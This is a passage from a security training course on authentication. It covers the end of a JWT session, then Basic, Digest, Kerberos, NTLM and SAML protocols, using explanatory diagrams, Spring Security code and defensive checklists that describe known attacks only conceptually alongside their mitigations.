            response.setStatus(HttpServletResponse.SC_UNAUTHORIZED);
            response.setContentType("application/json");
            response.getWriter().write("{\"error\": \"Invalid token\"}");
            return;
        }
        
        chain.doFilter(request, response);
    }
    
    @Override
    protected boolean shouldNotFilter(HttpServletRequest request) {
        String path = request.getRequestURI();
        return path.startsWith("/auth/") || 
               path.startsWith("/public/") ||
               path.equals("/health");
    }
}
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 7
```
□ ALWAYS explicitly specify algorithm (never trust token's alg header)
□ Use strong secrets: 256+ bits for HS256, proper key pairs for RS256
□ Short access token expiration (5-15 minutes)
□ Store refresh tokens server-side (can revoke)
□ HttpOnly + Secure + SameSite cookies for refresh tokens
□ Access tokens in memory (not localStorage)
□ Validate all claims: exp, iss, aud
□ Include jti for potential blacklisting
□ Implement token versioning or blacklist for revocation
□ Rotate refresh tokens on use
□ Never put sensitive data in JWT payload
□ Use RS256/ES256 for microservices (public key distribution)
□ Log authentication events
```

---

## 🚫 COMMON MISTAKES
```
1. "We use HS256 with 'secret' as the key"
   → Brute-forced in seconds. Use 256+ bits of random data.

2. "We trust the algorithm from the token header"
   → Algorithm confusion attack. Always specify expected algorithm.

3. "We store access tokens in localStorage for convenience"
   → XSS can steal them. Use memory + HttpOnly refresh cookies.

4. "Our JWTs don't expire, we'll revoke them manually"
   → JWTs are stateless, you CAN'T revoke them without extra infrastructure.
   → Use short expiration + refresh tokens.

5. "We include user permissions list in the JWT"
   → If list is long, token becomes huge. Just include roles or user ID.
   → Fetch detailed permissions on the server.

6. "We use the same key for all environments"
   → Different keys for dev/staging/prod. Leaked dev key shouldn't compromise prod.

7. "We only check signature, not expiration"
   → Always validate exp, iss, aud claims.
````

---
##  SESSION 7 COMPLETE

**Key Takeaways:**
- JWT = ``Header.Payload.Signature`` (payload is NOT encrypted!)
- HS256 for single service, RS256/ES256 for microservices
- NEVER trust the ``alg`` header - always specify expected algorithm
- Access tokens short-lived + in memory, Refresh tokens in ``HttpOnly`` cookies
- JWT revocation is hard - use short expiry + revocable refresh tokens
- Strong secrets: 256+ bits of cryptographically random data

# ENTERPRISE AUTHENTICATION PROTOCOLS SAML, Kerberos, and Legacy Protocols - The Corporate Authentication Landscape

## 1. BASIC AUTHENTICATION - The Simplest (and Most Dangerous)

### How Basic Auth Works

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      BASIC AUTHENTICATION                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  REQUEST (without credentials):                                         │
│  GET /api/data HTTP/1.1                                                 │
│  Host: api.example.com                                                  │
│                                                                         │
│  RESPONSE (challenge):                                                  │
│  HTTP/1.1 401 Unauthorized                                              │
│  WWW-Authenticate: Basic realm="API"                                    │
│                                                                         │
│  REQUEST (with credentials):                                            │
│  GET /api/data HTTP/1.1                                                 │
│  Host: api.example.com                                                  │
│  Authorization: Basic ZGVuaXo6cGFzc3dvcmQxMjM=                          │
│                        └──────────┬───────────┘                         │
│                                   │                                     │
│                    Base64("deniz:password123")                          │
│                                                                         │
│  ⚠️ CRITICAL: This is NOT encryption!                                  │
│  Base64 can be decoded by ANYONE:                                       │
│                                                                         │
│  $ echo "ZGVuaXo6cGFzc3dvcmQxMjM=" | base64 -d                         │
│  deniz:password123                                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Why Basic Auth is Dangerous

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      BASIC AUTH VULNERABILITIES                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  1. CREDENTIALS SENT EVERY REQUEST                                      │
│     • Password transmitted with EVERY API call                          │
│     • More exposure = more chance of interception                       │
│                                                                         │
│  2. NO ENCRYPTION (just encoding)                                       │
│     • Without HTTPS: Anyone on network sees credentials                 │
│     • Even WITH HTTPS: Server logs, proxies might capture               │
│                                                                         │
│  3. NO LOGOUT                                                           │
│     • Browser caches credentials                                        │
│     • No standard way to "logout"                                       │
│     • Credentials remain until browser closes                           │
│                                                                         │
│  4. CREDENTIAL PHISHING                                                 │
│     • Browser shows native login prompt                                 │
│     • Attackers can trigger prompt on malicious sites                   │
│     • Users trained to enter credentials when prompted                  │
│                                                                         │
│  5. NO PROTECTION AGAINST:                                              │
│     • Replay attacks (capture and resend)                               │
│     • Brute force (no built-in rate limiting)                           │
│     • Man-in-the-middle (without TLS)                                   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### When Basic Auth is Acceptable

```
✅ ACCEPTABLE USE CASES:

1. Internal tools over HTTPS + VPN
   • Low-risk internal APIs
   • Development environments
   • Must be over HTTPS

2. Machine-to-machine with API keys
   • API key in username field
   • Empty or dummy password
   • Still requires HTTPS

3. Simple webhook authentication
   • One-way communication
   • Limited scope
   • Combined with IP whitelisting


❌ NEVER USE FOR:

- User-facing login pages
- Anything over HTTP (non-TLS)
- High-security systems
- Public APIs
- Anything storing sensitive data
```

### Basic Auth in Spring Security

```java
@Configuration
@EnableWebSecurity
public class BasicAuthConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .requestMatchers("/api/**").authenticated()
            )
            .httpBasic(basic -> basic
                .realmName("MyAPI")
                .authenticationEntryPoint(customEntryPoint())
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            );
        
        return http.build();
    }
    
    @Bean
    public UserDetailsService userDetailsService() {
        // For demo only - use database in production!
        UserDetails user = User.builder()
            .username("api-client")
            .password(passwordEncoder().encode("secret-key"))
            .roles("API_CLIENT")
            .build();
        
        return new InMemoryUserDetailsManager(user);
    }
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }
}
```

---

## 2. DIGEST AUTHENTICATION - Slightly Better, Still Problematic

### How Digest Auth Works

IMPROVEMENT: Password is NOT sent over the wire! Instead, a HASH (digest) is computed and sent.                         
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      DIGEST AUTHENTICATION                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                                                                         │
│  FLOW:                                                                  │
│                                                                         │
│  1. Client requests resource                                            │
│     GET /api/data HTTP/1.1                                              │
│                                                                         │
│  2. Server sends challenge with NONCE (one-time random value)           │
│     HTTP/1.1 401 Unauthorized                                           │
│     WWW-Authenticate: Digest realm="API",                               │
│                       nonce="dcd98b7102dd2f0e",                         │
│                       qop="auth"                                        │
│                                                                         │
│  3. Client computes response:                                           │
│                                                                         │
│     HA1 = MD5(username:realm:password)                                  │
│     HA2 = MD5(method:uri)                                               │
│     response = MD5(HA1:nonce:nc:cnonce:qop:HA2)                        │
│                                                                         │
│  4. Client sends response:                                              │
│     GET /api/data HTTP/1.1                                              │
│     Authorization: Digest username="deniz",                             │
│                    realm="API",                                         │
│                    nonce="dcd98b7102dd2f0e",                            │
│                    uri="/api/data",                                     │
│                    response="6629fae49393a05397450978507c4ef1",         │
│                    qop=auth,                                            │
│                    nc=00000001,                                         │
│                    cnonce="0a4f113b"                                    │
│                                                                         │
│  5. Server computes same hash, compares                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Digest Auth - Better But Still Flawed
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      DIGEST AUTH ANALYSIS                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ✅ IMPROVEMENTS OVER BASIC:                                            │
│  • Password not sent over wire (hash instead)                           │
│  • Nonce prevents simple replay attacks                                 │
│  • Protection against eavesdropping (without TLS)                       │
│                                                                         │
│  ❌ STILL PROBLEMATIC:                                                  │
│                                                                         │
│  1. USES MD5 (broken hash algorithm!)                                   │
│     • MD5 has known collision vulnerabilities                           │
│     • Can be brute-forced relatively quickly                            │
│                                                                         │
│  2. SERVER MUST STORE PLAINTEXT OR HA1                                  │
│     • Server needs to compute same hash                                 │
│     • Either stores plaintext password OR HA1 (equivalent)              │
│     • If database stolen, passwords compromised                         │
│                                                                         │
│  3. NO MUTUAL AUTHENTICATION                                            │
│     • Server authenticates client                                       │
│     • Client doesn't authenticate server                                │
│     • Vulnerable to man-in-the-middle                                   │
│                                                                         │
│  4. COMPLEX IMPLEMENTATION                                              │
│     • Easy to get wrong                                                 │
│     • Many edge cases                                                   │
│                                                                         │
│  VERDICT: Use TLS + modern authentication instead                       │
│           Digest is a relic of pre-HTTPS era                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 3. KERBEROS - The Ticket-Based System

### What is Kerberos?

**==KEY CONCEPT:  "You prove your identity ONCE, then use TICKETS for services"==**  
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      KERBEROS OVERVIEW                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Kerberos = Network authentication protocol using TICKETS               │
│                                                                         │
│  • Developed at MIT (named after 3-headed dog guarding Hades)           │
│  • Used by Active Directory (Microsoft's enterprise directory)          │
│  • Default authentication for Windows domain environments               │
│  • Also used in Linux/Unix (MIT Kerberos, Heimdal)                      │
│                                                                         │
│                                                                         │
│  Like getting a wristband at a festival:                                │
│  1. Show ID at entrance (authenticate)                                  │
│  2. Get wristband (ticket)                                              │
│  3. Use wristband to access stages, bars, etc. (services)               │
│  4. Don't need to show ID again                                         │
│                                                                         │
│  COMPONENTS:                                                            │
│  • KDC (Key Distribution Center) - The authentication server            │
│    ├── AS (Authentication Service) - Verifies identity                  │
│    └── TGS (Ticket Granting Service) - Issues service tickets           │
│  • Client - User or application requesting access                       │
│  • Service - Resource the client wants to access                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Kerberos Flow (Simplified)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      KERBEROS AUTHENTICATION FLOW                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│   ┌──────────┐         ┌──────────────┐         ┌──────────────┐       │
│   │  CLIENT  │         │     KDC      │         │   SERVICE    │       │
│   │ (User)   │         │ (Domain      │         │ (File Server,│       │
│   │          │         │  Controller) │         │  Database)   │       │
│   └────┬─────┘         └──────┬───────┘         └──────┬───────┘       │
│        │                      │                        │                │
│        │ STEP 1: AS-REQ       │                        │                │
│        │ "I am deniz"         │                        │                │
│        │─────────────────────►│                        │                │
│        │                      │                        │                │
│        │ STEP 2: AS-REP       │                        │                │
│        │ TGT (Ticket Granting │                        │                │
│        │ Ticket) encrypted    │                        │                │
│        │ with user's key      │                        │                │
│        │◄─────────────────────│                        │                │
│        │                      │                        │                │
│        │ User decrypts with password                   │                │
│        │ (proves they know password)                   │                │
│        │                      │                        │                │
│        │ STEP 3: TGS-REQ      │                        │                │
│        │ "I want to access    │                        │                │
│        │  FileServer"         │                        │                │
│        │ + TGT                │                        │                │
│        │─────────────────────►│                        │                │
│        │                      │                        │                │
│        │ STEP 4: TGS-REP      │                        │                │
│        │ Service Ticket for   │                        │                │
│        │ FileServer           │                        │                │
│        │◄─────────────────────│                        │                │
│        │                      │                        │                │
│        │ STEP 5: AP-REQ                                │                │
│        │ Service Ticket + Authenticator                │                │
│        │───────────────────────────────────────────────►                │
│        │                                               │                │
│        │ STEP 6: AP-REP (optional)                     │                │
│        │ Server authentication                         │                │
│        │◄───────────────────────────────────────────────                │
│        │                                               │                │
│        │ ACCESS GRANTED                                │                │
│        │═══════════════════════════════════════════════►                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Kerberos Tickets Explained
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      KERBEROS TICKETS                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  TGT (Ticket Granting Ticket)                                           │
│  ─────────────────────────────                                          │
│  • Obtained after initial authentication                                │
│  • Encrypted with KDC's secret key                                      │
│  • Contains: Username, IP, validity period, session key                 │
│  • Used to request service tickets                                      │
│  • Typically valid for 8-10 hours                                       │
│  • Like a "master pass" at the festival                                 │
│                                                                         │
│  Service Ticket                                                         │
│  ──────────────                                                         │
│  • Obtained using TGT                                                   │
│  • Encrypted with SERVICE's secret key                                  │
│  • Contains: Username, service name, validity period, session key       │
│  • Presented to service for access                                      │
│  • Typically valid for 10 hours                                         │
│  • Like a "drink ticket" at the festival bar                            │
│                                                                         │
│                                                                         │
│  TICKET STRUCTURE (simplified):                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  TICKET                                                         │   │
│  │  ├── Realm: COMPANY.COM                                         │   │
│  │  ├── Principal: deniz@COMPANY.COM                               │   │
│  │  ├── Encrypted Part (with service key):                         │   │
│  │  │   ├── Session Key (for client-service communication)         │   │
│  │  │   ├── Client Principal                                       │   │
│  │  │   ├── Auth Time                                              │   │
│  │  │   ├── Start Time                                             │   │
│  │  │   ├── End Time                                               │   │
│  │  │   ├── Renew Till (if renewable)                              │   │
│  │  │   └── Client Address                                         │   │
│  │  └── Flags: FORWARDABLE, RENEWABLE, etc.                        │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Kerberos Security Benefits and Risks
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      KERBEROS SECURITY                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ✅ SECURITY BENEFITS:                                                  │
│                                                                         │
│  1. PASSWORDS NEVER SENT OVER NETWORK                                   │
│     • Password used to decrypt TGT locally                              │
│     • Only tickets and encrypted data transmitted                       │
│                                                                         │
│  2. MUTUAL AUTHENTICATION                                               │
│     • Client authenticates to server                                    │
│     • Server can authenticate to client (optional)                      │
│     • Protects against impersonation                                    │
│                                                                         │
│  3. LIMITED TICKET LIFETIME                                             │
│     • Tickets expire (typically 8-10 hours)                             │
│     • Compromised ticket has limited utility                            │
│                                                                         │
│  4. SINGLE SIGN-ON                                                      │
│     • Authenticate once, access many services                           │
│     • Better UX than entering password everywhere                       │
│                                                                         │
│                                                                         │
│  ❌ SECURITY RISKS:                                                     │
│                                                                         │
│  1. PASS-THE-TICKET ATTACK                                              │
│     • Attacker steals ticket from memory                                │
│     • Uses ticket to impersonate user                                   │
│     • Tools: Mimikatz, Rubeus                                           │
│                                                                         │
│  2. GOLDEN TICKET ATTACK                                                │
│     • Attacker steals KRBTGT account hash                              │
│     • Can forge TGT for ANY user (including non-existent)               │
│     • Persistent access even after password changes                     │
│     • Extremely dangerous!                                              │
│                                                                         │
│  3. SILVER TICKET ATTACK                                                │
│     • Attacker steals service account hash                              │
│     • Can forge service tickets for that service                        │
│     • Bypasses KDC entirely                                             │
│                                                                         │
│  4. KERBEROASTING                                                       │
│     • Request service ticket for any SPN                                │
│     • Ticket encrypted with service account password                    │
│     • Offline brute-force the password                                  │
│     • Works against weak service account passwords                      │
│                                                                         │
│  MITIGATION:                                                            │
│  • Strong, long passwords for service accounts                          │
│  • Regular rotation of KRBTGT password                                  │
│  • Protected Users security group                                       │
│  • Monitor for suspicious ticket requests                               │
│  • Credential Guard (Windows 10+)                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Kerberos in Java (JAAS/GSSAPI)

```java
// Kerberos authentication in Java uses JAAS (Java Authentication and Authorization Service)

// krb5.conf - Kerberos configuration
/*
[libdefaults]
    default_realm = COMPANY.COM
    dns_lookup_realm = false
    dns_lookup_kdc = false

[realms]
    COMPANY.COM = {
        kdc = dc1.company.com
        admin_server = dc1.company.com
    }

[domain_realm]
    .company.com = COMPANY.COM
    company.com = COMPANY.COM
*/

// login.conf - JAAS configuration
/*
KerberosLogin {
    com.sun.security.auth.module.Krb5LoginModule required
    useTicketCache=true
    renewTGT=true
    debug=true;
};
*/

// Java code to authenticate
public class KerberosAuthExample {
    
    public static void authenticate(String username, char[] password) throws LoginException {
        System.setProperty("java.security.krb5.conf", "/etc/krb5.conf");
        System.setProperty("java.security.auth.login.config", "/etc/login.conf");
        
        LoginContext lc = new LoginContext("KerberosLogin", new CallbackHandler() {
            @Override
            public void handle(Callback[] callbacks) {
                for (Callback cb : callbacks) {
                    if (cb instanceof NameCallback) {
                        ((NameCallback) cb).setName(username);
                    } else if (cb instanceof PasswordCallback) {
                        ((PasswordCallback) cb).setPassword(password);
                    }
                }
            }
        });
        
        lc.login();  // Authenticate to KDC, get TGT
        
        Subject subject = lc.getSubject();
        System.out.println("Authenticated as: " + subject.getPrincipals());
        
        // Now subject contains Kerberos credentials
        // Can be used to access Kerberos-protected services
    }
}
```

---

## 4. NTLM - The Legacy Protocol
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      NTLM (NT LAN Manager)                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  NTLM = Older Microsoft authentication protocol                         │
│                                                                         │
│  • Predecessor to Kerberos in Windows                                   │
│  • Still used as FALLBACK when Kerberos fails                          │
│  • Challenge-response protocol (like Digest Auth)                       │
│  • Uses MD4/MD5 hashes (weak!)                                          │
│                                                                         │
│                                                                         │
│  FLOW:                                                                  │
│  ┌──────────┐                               ┌──────────┐               │
│  │  CLIENT  │                               │  SERVER  │               │
│  └────┬─────┘                               └────┬─────┘               │
│       │                                          │                      │
│       │  1. NEGOTIATE (I want to authenticate)   │                      │
│       │─────────────────────────────────────────►│                      │
│       │                                          │                      │
│       │  2. CHALLENGE (here's a random nonce)    │                      │
│       │◄─────────────────────────────────────────│                      │
│       │                                          │                      │
│       │  3. RESPONSE (hash of password + nonce)  │                      │
│       │─────────────────────────────────────────►│                      │
│       │                                          │                      │
│       │  4. Server verifies (may check with DC)  │                      │
│       │                                          │                      │
│                                                                         │
│                                                                         │
│  ❌ WHY NTLM IS DANGEROUS:                                              │
│                                                                         │
│  1. PASS-THE-HASH ATTACK                                                │
│     • Attacker doesn't need password, just the hash                     │
│     • Hash is equivalent to password                                    │
│     • Tools: Mimikatz, psexec                                           │
│                                                                         │
│  2. NTLM RELAY ATTACK                                                   │
│     • Attacker intercepts NTLM authentication                           │
│     • Forwards to another server                                        │
│     • Gains access as the victim                                        │
│                                                                         │
│  3. WEAK HASHING                                                        │
│     • NTLM hash = MD4(password)                                         │
│     • No salt!                                                          │
│     • Rainbow tables exist for common passwords                         │
│                                                                         │
│  4. NO MUTUAL AUTHENTICATION                                            │
│     • Server doesn't prove identity to client                           │
│                                                                         │
│                                                                         │
│  WHEN NTLM IS STILL USED:                                               │
│  • Legacy applications that don't support Kerberos                      │
│  • Workgroup environments (no domain)                                   │
│  • When Kerberos fails (wrong time, DNS issues)                         │
│  • Cross-forest authentication in some cases                            │
│                                                                         │
│                                                                         │
│  MITIGATION:                                                            │
│  • Disable NTLMv1 (only allow NTLMv2)                                   │
│  • Enable Extended Protection for Authentication (EPA)                  │
│  • Prefer Kerberos wherever possible                                    │
│  • Monitor NTLM usage with auditing                                     │
│  • Consider disabling NTLM entirely (requires testing!)                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 5. SAML 2.0 - Enterprise Single Sign-On

### What is SAML?
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SAML 2.0 OVERVIEW                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SAML = Security Assertion Markup Language                              │
│                                                                         │
│  • XML-based standard for exchanging authentication data                │
│  • Enables Single Sign-On (SSO) across different organizations          │
│  • User authenticates ONCE at Identity Provider (IdP)                   │
│  • Can access multiple Service Providers (SPs) without re-login         │
│                                                                         │
│                                                                         │
│  USE CASES:                                                             │
│  • Enterprise SSO (login once, access all corporate apps)               │
│  • B2B federation (partners access your apps with their credentials)    │
│  • Cloud applications (Salesforce, Workday, etc.)                       │
│  • Government systems (cross-agency authentication)                     │
│                                                                         │
│                                                                         │
│  KEY COMPONENTS:                                                        │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  IDENTITY PROVIDER (IdP)                                        │   │
│  │  • Where users actually authenticate                            │   │
│  │  • Stores user credentials                                      │   │
│  │  • Issues SAML assertions                                       │   │
│  │  • Examples: Okta, Azure AD, ADFS, OneLogin                     │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SERVICE PROVIDER (SP)                                          │   │
│  │  • Your application                                             │   │
│  │  • Trusts the IdP                                               │   │
│  │  • Receives and validates SAML assertions                       │   │
│  │  • Examples: Your SaaS app, corporate apps                      │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SAML ASSERTION                                                 │   │
│  │  • XML document with authentication info                        │   │
│  │  • Digitally signed by IdP                                      │   │
│  │  • Contains: Who the user is, when they authenticated,          │   │
│  │              what they can access (attributes)                  │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### SAML SSO Flow (SP-Initiated)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SAML SP-INITIATED SSO FLOW                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│   ┌──────────┐         ┌──────────┐         ┌──────────┐               │
│   │  USER    │         │    SP    │         │   IdP    │               │
│   │ (Browser)│         │ (Your App)│        │ (Okta)   │               │
│   └────┬─────┘         └────┬─────┘         └────┬─────┘               │
│        │                    │                    │                      │
│        │ 1. Access app      │                    │                      │
│        │───────────────────►│                    │                      │
│        │                    │                    │                      │
│        │ 2. Not authenticated                    │                      │
│        │    Generate SAML AuthnRequest           │                      │
│        │                    │                    │                      │
│        │ 3. Redirect to IdP │                    │                      │
│        │◄───────────────────│                    │                      │
│        │    with AuthnRequest                    │                      │
│        │                    │                    │                      │
│        │ 4. Follow redirect ─────────────────────►                      │
│        │                    │                    │                      │
│        │                    │    5. IdP checks:  │                      │
│        │                    │       - Already    │                      │
│        │                    │         logged in? │                      │
│        │                    │       - If not,    │                      │
│        │                    │         show login │                      │
│        │ 6. Login page      │                    │                      │
│        │◄────────────────────────────────────────│                      │
│        │                    │                    │                      │
│        │ 7. Enter credentials                    │                      │
│        │─────────────────────────────────────────►                      │
│        │                    │                    │                      │
│        │                    │    8. Validate     │                      │
│        │                    │       credentials  │                      │
│        │                    │                    │                      │
│        │                    │    9. Generate     │                      │
│        │                    │       SAML Response│                      │
│        │                    │       (signed)     │                      │
│        │                    │                    │                      │
│        │ 10. Redirect to SP │                    │                      │
│        │◄────────────────────────────────────────│                      │
│        │     with SAML Response                  │                      │
│        │     (via POST to ACS URL)               │                      │
│        │                    │                    │                      │
│        │ 11. POST SAML Response                  │                      │
│        │───────────────────►│                    │                      │
│        │                    │                    │                      │
│        │                    │ 12. SP validates:  │                      │
│        │                    │     - Signature    │                      │
│        │                    │     - Issuer       │                      │
│        │                    │     - Audience     │                      │
│        │                    │     - Timestamps   │                      │
│        │                    │     - Conditions   │                      │
│        │                    │                    │                      │
│        │ 13. Create session │                    │                      │
│        │     Return app     │                    │                      │
│        │◄───────────────────│                    │                      │
│        │                    │                    │                      │
│        │ ACCESS GRANTED ✅  │                    │                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### SAML Assertion Structure

xml

```xml
<!-- Simplified SAML Response/Assertion -->
<samlp:Response 
    xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="_response123"
    InResponseTo="_request456"
    Destination="https://app.example.com/saml/acs"
    IssueInstant="2024-01-15T10:30:00Z">
    
    <!-- Who issued this response -->
    <saml:Issuer>https://idp.company.com</saml:Issuer>
    
    <!-- Digital signature (CRITICAL!) -->
    <ds:Signature>
        <ds:SignedInfo>
            <ds:Reference URI="#_assertion789">
                <ds:DigestValue>abc123...</ds:DigestValue>
            </ds:Reference>
        </ds:SignedInfo>
        <ds:SignatureValue>xyz789...</ds:SignatureValue>
        <ds:KeyInfo>
            <ds:X509Data>
                <ds:X509Certificate>MIIC...</ds:X509Certificate>
            </ds:X509Data>
        </ds:KeyInfo>
    </ds:Signature>
    
    <samlp:Status>
        <samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/>
    </samlp:Status>
    
    <!-- The actual assertion -->
    <saml:Assertion ID="_assertion789">
        
        <saml:Issuer>https://idp.company.com</saml:Issuer>
        
        <!-- WHO is authenticated -->
        <saml:Subject>
            <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">
                deniz@company.com
            </saml:NameID>
            <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
                <saml:SubjectConfirmationData
                    InResponseTo="_request456"
                    Recipient="https://app.example.com/saml/acs"
                    NotOnOrAfter="2024-01-15T10:35:00Z"/>
            </saml:SubjectConfirmation>
        </saml:Subject>
        
        <!-- Validity conditions -->
        <saml:Conditions 
            NotBefore="2024-01-15T10:29:00Z"
            NotOnOrAfter="2024-01-15T10:35:00Z">
            <saml:AudienceRestriction>
                <saml:Audience>https://app.example.com</saml:Audience>
            </saml:AudienceRestriction>
        </saml:Conditions>
        
        <!-- WHEN and HOW they authenticated -->
        <saml:AuthnStatement 
            AuthnInstant="2024-01-15T10:30:00Z"
            SessionIndex="_session123">
            <saml:AuthnContext>
                <saml:AuthnContextClassRef>
                    urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport
                </saml:AuthnContextClassRef>
            </saml:AuthnContext>
        </saml:AuthnStatement>
        
        <!-- Additional attributes (roles, groups, etc.) -->
        <saml:AttributeStatement>
            <saml:Attribute Name="firstName">
                <saml:AttributeValue>Deniz</saml:AttributeValue>
            </saml:Attribute>
            <saml:Attribute Name="lastName">
                <saml:AttributeValue>Developer</saml:AttributeValue>
            </saml:Attribute>
            <saml:Attribute Name="groups">
                <saml:AttributeValue>Developers</saml:AttributeValue>
                <saml:AttributeValue>Admins</saml:AttributeValue>
            </saml:Attribute>
        </saml:AttributeStatement>
        
    </saml:Assertion>
</samlp:Response>
```

### SAML Security Considerations
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SAML SECURITY                                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ✅ MUST VALIDATE:                                                      │
│                                                                         │
│  1. SIGNATURE VERIFICATION                                              │
│     • Response/Assertion MUST be signed                                 │
│     • Verify signature using IdP's public certificate                   │
│     • Reject unsigned or invalid signatures                             │
│                                                                         │
│  2. ISSUER VALIDATION                                                   │
│     • Issuer must match expected IdP                                    │
│     • Prevents assertion from wrong IdP being accepted                  │
│                                                                         │
│  3. AUDIENCE RESTRICTION                                                │
│     • Audience must include your SP entity ID                           │
│     • Prevents assertion meant for another SP                           │
│                                                                         │
│  4. TIME VALIDATION                                                     │
│     • NotBefore / NotOnOrAfter must be valid                           │
│     • Allow small clock skew (1-2 minutes)                              │
│     • Reject expired assertions                                         │
│                                                                         │
│  5. REPLAY PREVENTION                                                   │
│     • Track assertion IDs                                               │
│     • Reject duplicate assertions                                       │
│     • InResponseTo must match original request                          │
│                                                                         │
│  6. DESTINATION VALIDATION                                              │
│     • Destination must match your ACS URL                               │
│     • Prevents response forwarding attacks                              │
│                                                                         │
│                                                                         │
│  ❌ COMMON VULNERABILITIES:                                             │
│                                                                         │
│  1. SIGNATURE WRAPPING                                                  │
│     • Attacker moves signed element                                     │
│     • Adds malicious unsigned element                                   │
│     • Parser processes malicious element                                │
│     • MITIGATION: Strict XML parsing, proper signature validation       │
│                                                                         │
│  2. XML EXTERNAL ENTITY (XXE)                                          │
│     • SAML is XML - vulnerable to XXE                                   │
│     • Can read files, SSRF                                              │
│     • MITIGATION: Disable DTD processing                                │
│                                                                         │
│  3. GOLDEN SAML                                                         │
│     • Attacker steals IdP signing certificate                           │
│     • Can forge assertions for ANY user                                 │
│     • MITIGATION: Protect signing keys, HSM, rotation                   │
│                                                                         │
│  4. MISSING SIGNATURE VALIDATION                                        │
│     • Some implementations accept unsigned assertions!                  │
│     • MITIGATION: Always require and validate signatures                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### SAML in Spring Security

java

```java
// build.gradle
// implementation 'org.springframework.security:spring-security-saml2-service-provider'

@Configuration
@EnableWebSecurity
public class SamlSecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .saml2Login(saml2 -> saml2
                .loginPage("/saml/login")
                .defaultSuccessUrl("/dashboard")
                .failureUrl("/login?error")
            )
            .saml2Logout(saml2 -> saml2
                .logoutUrl("/saml/logout")
            );
        
        return http.build();
    }
    
    @Bean
    public RelyingPartyRegistrationRepository relyingPartyRegistrationRepository() {
        RelyingPartyRegistration registration = RelyingPartyRegistration
            .withRegistrationId("okta")
            .entityId("{baseUrl}/saml2/service-provider-metadata/{registrationId}")
            .assertionConsumerServiceLocation("{baseUrl}/login/saml2/sso/{registrationId}")
            .singleLogoutServiceLocation("{baseUrl}/logout/saml2/slo")
            
            // IdP configuration
            .assertingPartyDetails(party -> party
                .entityId("https://idp.company.com")
                .singleSignOnServiceLocation("https://idp.company.com/sso")
                .singleLogoutServiceLocation("https://idp.company.com/slo")
                .verificationX509Credentials(credentials -> 
                    credentials.add(idpVerificationCertificate()))
            )
            
            // SP signing configuration
            .signingX509Credentials(credentials ->
                credentials.add(spSigningCredential()))
            
            .build();
        
        return new InMemoryRelyingPartyRegistrationRepository(registration);
    }
    
    private Saml2X509Credential idpVerificationCertificate() {
        // Load IdP's public certificate (for verifying assertions)
        X509Certificate certificate = loadCertificate("classpath:idp-certificate.crt");
        return Saml2X509Credential.verification(certificate);
    }
    
    private Saml2X509Credential spSigningCredential() {
        // Load SP's private key and certificate (for signing requests)
        PrivateKey privateKey = loadPrivateKey("classpath:sp-private-key.pem");
